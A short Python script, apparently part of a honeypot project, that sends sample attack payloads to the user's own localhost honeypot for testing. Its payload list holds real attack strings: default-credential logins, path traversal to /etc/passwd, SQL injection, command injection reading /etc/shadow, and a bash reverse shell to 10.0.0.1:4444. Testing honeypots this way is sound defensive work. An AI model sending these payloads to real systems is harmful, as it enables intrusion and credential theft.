#!/usr/bin/env python3
"""
simulate_attack.py – Send fake attack payloads to your own honeypot for testing.
Usage: python simulate_attack.py
"""

import socket
import time
import random

TARGET = "127.0.0.1"

ATTACKS = [
    # (port, payload)
    (22,  b"SSH-2.0-libssh-0.9.3\r\nroot:toor\r\n"),
    (22,  b"SSH-2.0-OpenSSH\r\nadmin:admin123\r\n"),
    (21,  b"USER anonymous\r\nPASS evil@hacker.com\r\n"),
    (23,  b"admin\r\npassword\r\n"),
    (80,  b"GET /../../etc/passwd HTTP/1.1\r\nHost: target\r\n\r\n"),
    (80,  b"GET /?id=1 UNION SELECT username,password FROM users-- HTTP/1.1\r\nHost: target\r\n\r\n"),
    (80,  b"POST /cmd.php HTTP/1.1\r\nHost: target\r\n\r\ncmd=;cat /etc/shadow"),
    (8080,b"GET /shell.php?c=bash+-i+>&+/dev/tcp/10.0.0.1/4444+0>&1 HTTP/1.1\r\n\r\n"),
    (3306,b"\x00\x00\x00ROOT\x00password\x00"),
    (5900, b"RFB 003.008\n\x00\x02\x01\x02"),
]

def send_attack(port, payload):
    try:
        s = socket.socket()
        s.settimeout(3)
        s.connect((TARGET, port))
        time.sleep(0.2)
        s.recv(1024)          # read banner
        s.sendall(payload)
        time.sleep(0.2)
        s.close()
        print(f"  [+] Sent to port {port}: {payload[:40]}")
    except Exception as e:
        print(f"  [-] Port {port} error: {e}")

if __name__ == "__main__":
    print("\n[*] IntrudeX Attack Simulator")
    print("[*] Make sure main.py is running first!\n")
    time.sleep(1)

    for _ in range(3):
        attack = random.choice(ATTACKS)
        send_attack(*attack)
        time.sleep(random.uniform(0.3, 1.0))

    print("\n[*] Simulation done. Check your terminal and dashboard!")
